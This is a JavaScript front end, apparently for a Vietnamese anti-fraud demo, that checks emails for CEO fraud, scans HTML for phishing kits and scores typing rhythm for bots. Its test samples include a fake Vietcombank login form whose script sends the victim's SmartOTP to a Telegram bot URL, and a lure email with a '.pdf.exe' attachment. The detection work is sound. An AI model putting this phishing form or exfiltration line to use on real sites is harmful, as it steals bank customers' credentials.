(() => {
  const $ = (id) => document.getElementById(id);

  const keystrokeState = {
    lastKeyTime: 0,
    intervals: [],
    pasteDetected: false,
  };

  function escapeHtml(s) {
    return String(s ?? "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;");
  }

  async function postJson(url, body) {
    const res = await fetch(url, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify(body),
    });
    return res.json();
  }

  function renderBadge(id, env, portLabel) {
    if (typeof window.renderSourceBadge === "function") {
      window.renderSourceBadge(id, env, portLabel);
      return;
    }
    const el = $(id);
    if (!el || !env) return;
    const live = env.viaLiveService === true;
    const ms = env.meta?.latencyMs ?? 1;
    el.className = `engine-badge ${live ? "live" : "fallback"}`;
    el.textContent = live
      ? `● LIVE BACKEND (${env.upstreamTarget || portLabel}) · ${ms}ms`
      : `⚡ LOCAL FALLBACK · ${ms}ms`;
  }

  // ========================================================================
  // 1. EMAIL BEC & SPF/DKIM INSPECTOR
  // ========================================================================
  async function runEmailBec(preset) {
    if (preset === "ceo_fraud") {
      $("becFrom").value = "ceo@corp-vn.example";
      $("becReplyTo").value = "urgent-finance@external-spoof.example";
      $("becSubject").value = "[KHẨN & BÍ MẬT] Tổng Giám Đốc yêu cầu đổi STK thanh toán đối tác ngay hôm nay";
      $("becSpf").value = "fail";
      $("becDkim").value = "fail";
      $("becAttachment").value = "HopDong_DoiSTK_2026.pdf.exe";
      $("becBody").value =
        "[Dữ liệu mô phỏng] Em chuyển khoản gấp 850 triệu vào STK mới 990000000101 trong 15 phút, giữ bí mật tuyệt đối không báo phòng khác và mở file đính kèm HopDong_DoiSTK_2026.pdf.exe.";
    }

    const payload = {
      from: $("becFrom").value.trim(),
      replyTo: $("becReplyTo").value.trim(),
      subject: $("becSubject").value.trim(),
      body: $("becBody").value.trim(),
      spf: $("becSpf").value,
      dkim: $("becDkim").value,
      dmarc: $("becSpf").value === "fail" ? "fail" : "pass",
      attachments: $("becAttachment").value.trim() ? [$("becAttachment").value.trim()] : [],
    };

    const env = await postJson("/api/scam/analyze-email", payload);
    if (!env.success || !env.data) return;
    const d = env.data;
    renderBadge("becBadge", env, ":4002");

    $("becResult").classList.remove("hidden");
    const tone = d.verdict === "BLOCK" ? "danger" : d.verdict === "WARN" ? "warn" : "safe";
    $("becVerdictBanner").className = `big-verdict-banner ${tone}`;
    $("becVerdictBanner").innerHTML = `<span>${tone === "danger" ? "🚨 EMAIL BEC / CEO FRAUD & MÃ ĐỘC .PDF.EXE!" : "✅ EMAIL CHƯA PHÁT HIỆN RỦI RO BEC"}</span><span>${d.verdict} (${d.riskScore}/100)</span>`;
    $("becFlagsList").innerHTML = (d.flags || []).map((f) => `<li>${escapeHtml(f)}</li>`).join("");
    $("becRecText").textContent = d.recommendation || "";
  }

  // ========================================================================
  // 2. PHISHING KIT TELEGRAM-EXFIL HTML DOM SCANNER
  // ========================================================================
  const SAMPLE_TELEGRAM_PHISH_HTML = [
    `<form id="vcb-fake-login" action="/verify">`,
    `  <h2>Xác thực Sinh trắc học Vietcombank Digibank</h2>`,
    `  <input name="username" placeholder="Số điện thoại" />`,
    `  <input name="smartotp" placeholder="Nhập mã SmartOTP 6 số" />`,
    `  <button type="submit">Xác nhận ngay</button>`,
    `</form>`,
    `<script>`,
    `  document.getElementById("vcb-fake-login").onsubmit = (e) => {`,
    `    e.preventDefault();`,
    `    fetch("https://api.telegram.org/bot79910022:AAFakeHackerToken/sendMessage?chat_id=998877&text=" + smartotp.value);`,
    `  };`,
    `</script>`,
  ].join("\n");

  async function runHtmlDomScan() {
    const html = $("domHtmlInput").value;
    if (!html.trim()) return;

    const env = await postJson("/api/scam/analyze-html-dom", {
      html,
      url: "https://vietcombamk-verify.example/login",
    });
    if (!env.success || !env.data) return;
    const d = env.data;
    renderBadge("domBadge", env, ":4002");

    $("domResult").classList.remove("hidden");
    const bad = d.verdict === "BLOCK";
    $("domVerdictBanner").className = `big-verdict-banner ${bad ? "danger" : "safe"}`;
    $("domVerdictBanner").innerHTML = `<span>${escapeHtml(d.summary)}</span><span>${d.verdict} (${d.riskScore}/100)</span>`;

    const hitMap = new Map();
    for (const f of d.flaggedLines || []) hitMap.set(f.lineNumber, f);

    $("domHighlightedView").innerHTML = html
      .split(/\r?\n/)
      .map((line, idx) => {
        const ln = idx + 1;
        const hit = hitMap.get(ln);
        return `<div class="code-line ${hit ? "code-line-hit" : ""}"><span class="ln">${ln}</span><code>${escapeHtml(line || " ")}</code>${hit ? `<span class="cwe-pill">${escapeHtml(hit.severity)} · EXFIL</span>` : ""}</div>`;
      })
      .join("");

    $("domFlagsList").innerHTML = (d.flaggedLines || [])
      .map((f) => `<li><strong>Dòng ${f.lineNumber}:</strong> ${escapeHtml(f.reason)}</li>`)
      .join("");
  }

  // ========================================================================
  // 3. LIVE KEYSTROKE BIOMETRICS & ANTI-RAT BOT LAB
  // ========================================================================
  function updateLiveIntervalsPreview() {
    const el = $("bioLiveIntervals");
    if (!el) return;
    const arr = keystrokeState.intervals.slice(-14);
    el.textContent = arr.length
      ? `Nhịp gõ đo được (${keystrokeState.intervals.length} phím): [${arr.join("ms, ")}ms] · Paste: ${keystrokeState.pasteDetected ? "CÓ" : "KHÔNG"}`
      : "Hãy gõ trực tiếp vào ô trên để hệ thống đo khoảng cách từng cú gõ phím (ms thật)...";
  }

  async function submitBehavioralScore(overridePayload) {
    const payload = overridePayload || {
      interKeyIntervalsMs: keystrokeState.intervals,
      pasteDetected: keystrokeState.pasteDetected,
      activeCallDetected: $("bioActiveCall")?.checked || false,
      fieldName: "recipient_account",
    };

    const env = await postJson("/api/scam/intel/behavioral-score", payload);
    if (!env.success || !env.data) return;
    const d = env.data;
    renderBadge("bioBadge", env, ":4002");

    $("bioResult").classList.remove("hidden");
    const tone = d.verdict === "BLOCK" || d.verdict === "HOLD_GUARDIAN" ? "danger" : d.verdict === "WARN" ? "warn" : "safe";
    $("bioVerdictBanner").className = `big-verdict-banner ${tone}`;
    $("bioVerdictBanner").innerHTML = `<span>${escapeHtml(d.behavioralProfile)}</span><span>${d.verdict} (${d.riskScore}/100)</span>`;
    $("bioMeanMs").textContent = `${d.metrics?.meanIntervalMs ?? 0} ms`;
    $("bioStdDevMs").textContent = `${d.metrics?.stdDevMs ?? 0} ms`;
    $("bioSampleCount").textContent = `${d.metrics?.sampleCount ?? 0} phím`;
    $("bioSignalsList").innerHTML = (d.signals || []).map((s) => `<li>${escapeHtml(s)}</li>`).join("");
  }

  function initBecAndBiometrics() {
    $("btnLoadCeoFraud")?.addEventListener("click", () => runEmailBec("ceo_fraud"));
    $("formEmailBec")?.addEventListener("submit", (e) => {
      e.preventDefault();
      runEmailBec();
    });

    $("btnLoadTelegramPhish")?.addEventListener("click", () => {
      $("domHtmlInput").value = SAMPLE_TELEGRAM_PHISH_HTML;
      runHtmlDomScan();
    });
    $("formHtmlDom")?.addEventListener("submit", (e) => {
      e.preventDefault();
      runHtmlDomScan();
    });

    const input = $("bioTypingInput");
    if (input) {
      input.addEventListener("keydown", () => {
        const now = performance.now();
        if (keystrokeState.lastKeyTime > 0) {
          const delta = Math.round(now - keystrokeState.lastKeyTime);
          if (delta < 2000) keystrokeState.intervals.push(delta);
        }
        keystrokeState.lastKeyTime = now;
        updateLiveIntervalsPreview();
      });
      input.addEventListener("paste", () => {
        keystrokeState.pasteDetected = true;
        updateLiveIntervalsPreview();
      });
    }

    $("btnBioReset")?.addEventListener("click", () => {
      keystrokeState.lastKeyTime = 0;
      keystrokeState.intervals = [];
      keystrokeState.pasteDetected = false;
      if ($("bioTypingInput")) $("bioTypingInput").value = "";
      updateLiveIntervalsPreview();
    });

    $("btnBioScoreLive")?.addEventListener("click", () => submitBehavioralScore());

    $("btnBioSimRatBot")?.addEventListener("click", () => {
      const botIntervals = [8, 8, 9, 8, 8, 8, 7, 8, 8, 9, 8, 8];
      keystrokeState.intervals = botIntervals;
      keystrokeState.pasteDetected = false;
      if ($("bioTypingInput")) $("bioTypingInput").value = "990000000101 (RAT Bot 8ms)";
      updateLiveIntervalsPreview();
      submitBehavioralScore({
        interKeyIntervalsMs: botIntervals,
        pasteDetected: false,
        activeCallDetected: false,
        fieldName: "recipient_account",
      });
    });

    $("btnBioSimCoercedPaste")?.addEventListener("click", () => {
      keystrokeState.intervals = [420];
      keystrokeState.pasteDetected = true;
      if ($("bioActiveCall")) $("bioActiveCall").checked = true;
      if ($("bioTypingInput")) $("bioTypingInput").value = "990000000101 (Dán trong cuộc gọi)";
      updateLiveIntervalsPreview();
      submitBehavioralScore({
        interKeyIntervalsMs: [420],
        pasteDetected: true,
        activeCallDetected: true,
        fieldName: "recipient_account",
      });
    });
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", initBecAndBiometrics);
  } else {
    initBecAndBiometrics();
  }
})();
